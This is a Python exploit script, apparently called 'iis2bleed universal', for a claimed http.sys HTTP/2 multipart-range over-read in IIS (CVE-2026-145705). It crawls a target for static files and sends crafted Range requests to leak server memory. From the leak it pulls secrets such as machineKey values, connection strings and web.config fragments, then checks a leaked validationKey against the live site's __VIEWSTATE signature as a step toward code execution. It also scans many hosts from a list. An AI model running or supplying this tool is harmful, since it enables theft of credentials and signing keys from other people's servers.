#!/usr/bin/env python3
# /// script
# requires-python = ">=3.9"
# dependencies = ["h2"]
# ///
"""iis2bleed universal leak stage (CVE-2026-145705).

Detects the http.sys stale range-count over-read, assembles the disclosed
out-of-bounds region, extracts secrets, and verifies a leaked validationKey
against the live application's own __VIEWSTATE MAC.

Protocol primitives live in iis2bleed_core.py (original implementation).

Usage:
    iis2bleed_universal.py https://host/app/
    iis2bleed_universal.py https://host/app/ --vehicle /app/logo.png \
        --file web.config --verify-page /app/page.aspx --json result.json

Exit status: 0 if a finding was confirmed, 1 otherwise.
"""

import argparse
import json
import os
import re
import sys
from urllib.parse import urlsplit

import iis2bleed_core as core

MIN_VEHICLE = 4096
MAX_VEHICLE = 256 * 1024

WELL_KNOWN_VEHICLES = [
    "/iisstart.png", "/_IISSTART.png", "/iisstart.htm",
    "/assets/logo.png", "/images/logo.png", "/img/logo.png", "/logo.png",
    "/favicon.ico", "/css/site.css", "/js/site.js", "/Content/logo.png",
]

STATIC_EXTENSIONS = (
    ".png", ".jpg", ".jpeg", ".gif", ".ico", ".css", ".js", ".woff",
    ".woff2", ".svg", ".bin", ".dat", ".txt", ".xml", ".htm", ".html",
)


def log(msg):
    print(msg, flush=True)


def warm(path):
    """Cache-warming URL variant: warms the worker file cache without
    populating the kernel URI cache for the URL we probe."""
    return path + ("&" if "?" in path else "?") + "iis2bleed_warm=1"


def discover_vehicles(host, port, tls, base, timeout, insecure):
    page = core.http1_page(host, port, base, tls=tls, insecure=insecure,
                           timeout=timeout)
    if not page:
        return []
    refs = re.findall(r'''(?:src|href)\s*=\s*["']([^"'?#]+)["']''', page,
                      re.IGNORECASE)
    found = []
    base_dir = base.rsplit("/", 1)[0]
    for ref in refs:
        ref = ref.strip()
        if not ref.lower().split("?", 1)[0].endswith(STATIC_EXTENSIONS):
            continue
        if ref.startswith("//") or re.match(r"^[a-z]+:", ref, re.IGNORECASE):
            continue
        path = ref if ref.startswith("/") else f"{base_dir}/{ref}".replace("//", "/")
        if path not in found:
            found.append(path)
    return found


class Plan:
    def __init__(self, file_candidates, markers, vehicles):
        self.file_candidates = file_candidates
        self.markers = markers
        self.vehicles = vehicles


def build_plan(args, base, discovered):
    files = [p.strip() for p in (args.files or args.file or "web.config").split(",")
             if p.strip()]
    candidates, seen = [], set()
    for name in files:
        full = name if name.startswith("/") else f"{base.rstrip('/')}/{name.lstrip('/')}"
        for candidate in core.file_request_candidates(full):
            if candidate not in seen:
                seen.add(candidate)
                candidates.append(candidate)

    if args.expect:
        markers = [args.expect.encode()]
    else:
        markers = []
        for name in files:
            ext = name.rsplit(".", 1)[-1].lower() if "." in name else ""
            if ext in ("config", "xml"):
                for marker in (b"<configuration", b"<machineKey",
                               b"<connectionStrings", b"<appSettings",
                               b"<system.web", b"<?xml"):
                    if marker not in markers:
                        markers.append(marker)

    if args.vehicle:
        vehicles = ["/" + args.vehicle.lstrip("/")]
    else:
        vehicles = []
        for v in list(discovered) + WELL_KNOWN_VEHICLES:
            if v not in vehicles:
                vehicles.append(v)

    log(f"[*] Target files: {', '.join(files)}")
    log(f"[*] Request candidates ({len(candidates)}): {candidates[:20]}")
    log(f"[*] Expected markers: {', '.join(m.decode() for m in markers) or '(none)'}")
    log(f"[*] Vehicle candidates ({len(vehicles)}): {vehicles[:20]}\n")
    return Plan(candidates, markers, vehicles)


class Engine:
    def __init__(self, host, port, tls, args):
        self.host, self.port, self.tls, self.args = host, port, tls, args
        self.session = core.H2Session(host, port, tls=tls, timeout=args.timeout,
                                      insecure=args.insecure,
                                      max_body=args.max_body)

    def close(self):
        self.session.close()

    def ensure(self, vehicle):
        try:
            self.session.get(warm(vehicle))
            return
        except (core.H2Error, OSError):
            pass
        log("[i] Reconnecting and re-warming the vehicle cache")
        self.session.connect()
        self.session.get(warm(vehicle))
        self.session.get(warm(vehicle))

    def prepare(self, vehicle):
        snapshots, statuses = [], []
        for _ in range(2):
            status, headers, body = self.session.get(warm(vehicle))
            statuses.append(status)
            if status != 200:
                return None, None, f"HTTP {status}", statuses
            if headers.get("content-encoding", "identity").lower() != "identity":
                return None, None, "content-encoding", statuses
            if not MIN_VEHICLE <= len(body) <= MAX_VEHICLE:
                return None, None, f"size {len(body)} outside bounds", statuses
            length = headers.get("content-length")
            if length and int(length) != len(body):
                return None, None, "Content-Length mismatch", statuses
            snapshots.append(body)
        if snapshots[0] != snapshots[1]:
            return None, None, "vehicle changed between hits", statuses
        return len(snapshots[1]), snapshots[1], None, statuses

    def distances(self, size):
        if self.args.n_sweep:
            return [n for n in self.args.n_sweep if 0 < n < size]
        values = set()
        n = 64
        while n < min(size, 262144):
            values.add(n)
            n *= 2
        for near in (size - 1, size - 2, size // 2, size // 2 + 256,
                     size // 4, 12288, 10240, 6144, 3072):
            if 0 < near < size:
                values.add(near)
        values = sorted(values)
        if self.args.n_max:
            values = [n for n in values if n <= self.args.n_max]
        return values

    def sweep(self, result, vehicle, vehicle_body, markers):
        size = len(vehicle_body)
        stats = {"reqs": 0, "ok206": 0, "stale": 0, "reset": 0,
                 "err": 0, "no206": 0}
        for n in self.distances(size):
            stats["reqs"] += 1
            try:
                status, headers, body = self.session.get(
                    vehicle, [("range", f"bytes={size}-,{n}-")])
            except core.StreamReset:
                stats["reset"] += 1
                continue
            except (core.H2Error, OSError) as error:
                stats["err"] += 1
                log(f"    [i] connection error at N={n}: {error}")
                try:
                    self.ensure(vehicle)
                except (core.H2Error, OSError) as fatal:
                    return stats, str(fatal)
                continue
            if status != 206:
                stats["no206"] += 1
                continue
            stats["ok206"] += 1
            parts = core.parse_byte_ranges(body, headers.get("content-type"))
            try:
                stale, evidence = core.validate_stale_part(parts, n, vehicle_body, body)
            except core.NotStale as error:
                if self.args.verbose:
                    log(f"    N={n}: 206; {error.reason}")
                continue
            stats["stale"] += 1
            result["vulnerable_signature"] = True
            record_sample(result, self.args, vehicle, n, size, stale,
                          evidence, markers)
        return stats, None

    def trial(self, result, vehicle, plan):
        report = {"path": vehicle, "qualified": False}
        try:
            size, body, reason, statuses = self.prepare(vehicle)
        except (core.H2Error, OSError) as error:
            report["reason"] = str(error)
            return "inconclusive", report
        if size is None:
            report["reason"] = reason
            log(f"[-] {vehicle}: unsuitable ({reason})")
            return "skipped", report
        report.update({"qualified": True, "size": size,
                       "cache_statuses": statuses,
                       "vehicle_sha256": core.sha256_hex(body)})
        log(f"[+] Vehicle qualified: {vehicle} ({size} bytes, {size // 1024} KB)")

        for candidate in plan.file_candidates:
            statuses = []
            try:
                for _ in range(2):
                    status, _h, _b = self.session.get(candidate)
                    statuses.append(status)
            except core.StreamReset as error:
                statuses = [str(error)]
            except (core.H2Error, OSError) as error:
                report["reason"] = str(error)
                return "inconclusive", report
            report.setdefault("placement", []).append(
                {"path": candidate, "statuses": statuses})
            log(f"    GET {candidate} x2 -> {statuses}")

        stats, error = self.sweep(result, vehicle, body, plan.markers)
        report["sweep"] = stats
        log(f"    Sweep: {stats['reqs']} reqs - {stats['ok206']}x 206 "
            f"({stats['stale']}x exact wrapped), {stats['no206']}x non-206, "
            f"{stats['reset']}x RST, {stats['err']}x conn errors")
        if error:
            report["reason"] = error
            return "inconclusive", report
        return ("confirmed" if stats["stale"] else "complete"), report


def new_result(host, port):
    return {
        "target": f"{host}:{port}",
        "vulnerable_signature": False,
        "target_marker_observed": False,
        "viewstate_signing_key_verified": False,
        "application_path_validated": False,
        "rce_ready": False,
        "leaks": {},
        "findings": [],
        "samples": [],
        "machine_key_assessments": [],
        "key_validation": [],
        "file_region_samples": [],
        "file_regions": [],
        "vehicles_tried": [],
        "recovered_over_read": {},
    }


def record_sample(result, args, vehicle, n, size, stale, evidence, markers):
    tail = stale.data[-n:]
    result["samples"].append({
        "vehicle": vehicle, "n": n,
        "public_prefix_length": size - n,
        "out_of_bounds_tail_length": len(tail),
        "out_of_bounds_tail_sha256": core.sha256_hex(tail),
        "evidence": evidence,
    })
    log(f"[!] Exact stale-count primitive: bytes {n}-{n - 2}/{size}; "
        f"final {len(tail)}-byte tail is out-of-bounds")
    result.setdefault("_tails", {}).setdefault(vehicle, []).append(tail)
    if args.save_leak:
        path = f"{args.save_leak}_{n}.bin"
        with open(path, "wb") as output:
            output.write(tail)
        log(f"    [*] tail saved: {path}")

    grouped = {}
    for hit in core.scan_secrets(tail):
        shown = hit["value"].decode("utf-8", "replace")
        bucket = grouped.setdefault(hit["name"], [])
        if shown not in bucket:
            bucket.append(shown)
        result["findings"].append({"vehicle": vehicle, "n": n,
                                   "offset_in_tail": hit["offset"],
                                   "name": hit["name"], "value": shown})
    for name, values in grouped.items():
        result["leaks"].setdefault(name, [])
        for value in values:
            if value not in result["leaks"][name]:
                result["leaks"][name].append(value)
        log(f"    [+] {name}: {values[0][:160]}"
            + (f" (+{len(values) - 1} more)" if len(values) > 1 else ""))

    for assessment in core.assess_machine_keys(tail):
        assessment.update({"vehicle": vehicle, "n": n})
        result["machine_key_assessments"].append(assessment)

    found = [m for m in markers if m in tail]
    if found:
        result["target_marker_observed"] = True
        regions = []
        for marker in found:
            for region in core.extract_file_regions(tail, marker):
                if region not in regions:
                    regions.append(region)
        result["file_region_samples"].append({
            "vehicle": vehicle, "n": n,
            "markers": [m.decode("utf-8", "replace") for m in found],
            "regions": [r.decode("latin1") for r in regions],
        })
        result["file_regions"].extend(r.decode("latin1") for r in regions)
        log("    [+] Requested target marker found in this tail")


def merge_tails(tails):
    merged = bytearray(max(tails, key=len))
    for tail in tails:
        for i, byte in enumerate(tail):
            if merged[i] != byte:
                merged[i] = ord("?")
    return bytes(merged)


def validate_keys(result, args, host, port, tls):
    keys = result["leaks"].get("validationKey") or []
    if not keys:
        return
    pages = [args.verify_page] if args.verify_page else [
        "/iis2bleed/app.aspx", "/app.aspx", "/default.aspx", "/Default.aspx"]
    for page in pages:
        html = core.http1_page(host, port, page, tls=tls,
                               insecure=args.insecure, timeout=args.timeout,
                               max_body=args.max_body)
        if not html:
            continue
        viewstate = core.VIEWSTATE_FIELD_RE.search(html)
        if not viewstate:
            log(f"[-] Key validation: {page} has no signed __VIEWSTATE")
            continue
        generator = core.GENERATOR_FIELD_RE.search(html)
        generator_hex = generator.group(1).rjust(8, "0") if generator else None
        for key in keys:
            scheme = core.verify_viewstate(viewstate.group(1), key,
                                           generator_hex, page)
            record = {"page": page, "viewstate_generator": generator_hex,
                      "validation_key_prefix": key[:16], "verified": bool(scheme)}
            if scheme:
                record.update(scheme)
                result["viewstate_signing_key_verified"] = True
                result["application_path_validated"] = True
                for assessment in result["machine_key_assessments"]:
                    assessment["application_path_validated"] = True
                    assessment["key_validation_succeeded"] = True
                log(f"[!] Leaked validationKey VERIFIED against {page} "
                    f"({scheme['compatibility_mode']}; {scheme['validation_algorithm']})")
                log("    [!] Live signing key verified. RCE still needs a gadget "
                    "present in the application; none is delivered here.")
            else:
                log(f"[i] Leaked validationKey did NOT match {page}")
            result["key_validation"].append(record)
        return


def run_target(target, args):
    parsed = urlsplit(target if "//" in target else "//" + target, scheme="https")
    tls = parsed.scheme == "https"
    host = parsed.hostname
    port = parsed.port or (443 if tls else 80)
    base = parsed.path or "/"

    log(f"\n[*] iis2bleed universal - {host}:{port} ({'TLS/h2' if tls else 'h2c'})")
    try:
        probe = core.H2Session(host, port, tls=tls, timeout=args.timeout,
                               insecure=args.insecure, max_body=args.max_body)
    except core.H2Error as error:
        log(f"[-] No HTTP/2: {error}")
        return {"target": f"{host}:{port}", "http2": False}, 2
    try:
        if args.probe:
            status, _h, _b = probe.get(base)
            log(f"[+] HTTP/2 active - GET {base} -> {status}")
            return ({"target": f"{host}:{port}", "probe_only": True,
                     "http2": True, "status": status}, 0)
        discovered = []
        if not args.vehicle and not args.no_crawl:
            discovered = discover_vehicles(host, port, tls, base,
                                           args.timeout, args.insecure)
            if discovered:
                log(f"[i] Crawled static assets: {discovered[:10]}")
    finally:
        probe.close()

    result = new_result(host, port)
    plan = build_plan(args, base, discovered)
    engine = Engine(host, port, tls, args)
    try:
        for vehicle in plan.vehicles:
            state, report = engine.trial(result, vehicle, plan)
            result["vehicles_tried"].append(report)
            if state == "inconclusive":
                result["trial_inconclusive"] = True
                result["inconclusive_reason"] = report.get("reason")
                break
            if state == "confirmed":
                break
    finally:
        engine.close()

    for vehicle, tails in result.pop("_tails", {}).items():
        merged = merge_tails(tails)
        result["recovered_over_read"][vehicle] = {
            "tail_count": len(tails),
            "tail_lengths": sorted(len(t) for t in tails),
            "merged_length": len(merged),
            "merged_sha256": core.sha256_hex(merged),
            "merged_preview": merged[:512].decode("latin1"),
        }

    validate_keys(result, args, host, port, tls)

    if result["vulnerable_signature"]:
        log(f"[+] Confirmed primitive; target marker "
            f"{'observed' if result['target_marker_observed'] else 'not observed'}")
    elif result.get("trial_inconclusive"):
        log("[-] Trial inconclusive: " + str(result.get("inconclusive_reason")))
    else:
        log("[-] No exact request-bound wrapped range with the tested vehicles/N values")

    if args.json:
        with open(args.json, "w", encoding="utf-8") as output:
            json.dump(result, output, indent=2)
        log(f"[i] Result written to {args.json}")
    return result, (0 if result["vulnerable_signature"] else 1)


def result_status(result):
    if result.get("probe_only"):
        return "HTTP/2 active" if result.get("http2") else "no HTTP/2"
    if result.get("http2") is False:
        return "no HTTP/2 (not reachable via this route)"
    if result.get("viewstate_signing_key_verified"):
        return "VULNERABLE - machineKey leaked; live signing key verified"
    if result.get("file_regions"):
        return "VULNERABLE - target file leaked"
    if result.get("leaks"):
        return "VULNERABLE - secrets: " + ", ".join(sorted(result["leaks"]))
    if result.get("vulnerable_signature"):
        return "VULNERABLE - stale-slot primitive (memory disclosure)"
    if result.get("trial_inconclusive"):
        return "INCONCLUSIVE - connection error"
    return "NOT OBSERVED - no exact request-bound wrapped range"


def build_parser():
    p = argparse.ArgumentParser(
        description="Universal http.sys multipart-range over-read assessment.")
    p.add_argument("targets", nargs="*", help="targets, e.g. https://host/app/")
    p.add_argument("--hosts", metavar="FILE", help="targets file, one per line")
    p.add_argument("--probe", action="store_true", help="only check HTTP/2")
    p.add_argument("--vehicle", help="fixed vehicle path")
    p.add_argument("--no-crawl", action="store_true",
                   help="skip static-asset discovery from the target page")
    p.add_argument("--file", metavar="PATH[,PATH...]",
                   help="target file(s), default web.config")
    p.add_argument("--files", metavar="PATH[,PATH...]", help="alias of --file")
    p.add_argument("--expect", metavar="TEXT",
                   help="marker expected only in the out-of-bounds tail")
    p.add_argument("--json", metavar="FILE", help="save structured result")
    p.add_argument("--save-leak", metavar="PREFIX",
                   help="save each validated tail as PREFIX_<N>.bin")
    p.add_argument("--verbose", action="store_true")
    p.add_argument("--verify-page", metavar="PATH",
                   help="ASP.NET page used to validate a leaked validationKey")
    p.add_argument("--insecure", action="store_true")
    p.add_argument("--timeout", type=float, default=15.0)
    p.add_argument("--max-body", type=int, default=1024 * 1024)
    p.add_argument("--n-sweep", metavar="N[,N...]", help="explicit distances")
    p.add_argument("--n-max", type=int, help="cap on generated distances")
    return p


def main():
    parser = build_parser()
    args = parser.parse_args()
    if args.n_sweep:
        args.n_sweep = [int(x) for x in args.n_sweep.replace(" ", "").split(",") if x]
    if args.timeout <= 0:
        parser.error("--timeout must be positive")
    if args.max_body < 576 * 1024:
        parser.error("--max-body must be at least 589824")

    hosts = list(args.targets)
    if args.hosts:
        with open(args.hosts) as handle:
            hosts.extend(line.strip() for line in handle
                         if line.strip() and not line.startswith("#"))
    if not hosts:
        parser.error("specify at least one target")

    summary = []
    for target in hosts:
        options = args
        if len(hosts) > 1 and args.json:
            import copy
            options = copy.copy(args)
            safe = re.sub(r"[^A-Za-z0-9._-]", "_",
                          target.split("//")[-1].strip("/"))
            root, ext = os.path.splitext(args.json)
            options.json = f"{root}_{safe}{ext or '.json'}"
        try:
            result, code = run_target(target, options)
        except Exception as error:  # noqa: BLE001 - isolate per target
            log(f"[!] Error on {target}: {error}")
            result, code = {"target": target, "error": str(error)}, 1
        summary.append((target, result, code))

    log("\n[=] SUMMARY " + "=" * 50)
    for target, result, _code in summary:
        log(f"    {target:<60} {result_status(result)}")
    if args.probe:
        return 0 if all(code == 0 for _, _, code in summary) else 1
    vulnerable = sum(1 for _, r, _ in summary
                     if r.get("vulnerable_signature") or r.get("file_regions")
                     or r.get("leaks"))
    log(f"[=] {vulnerable}/{len(summary)} target(s) with a confirmed over-read finding")
    return 0 if vulnerable else 1


if __name__ == "__main__":
    sys.exit(main())
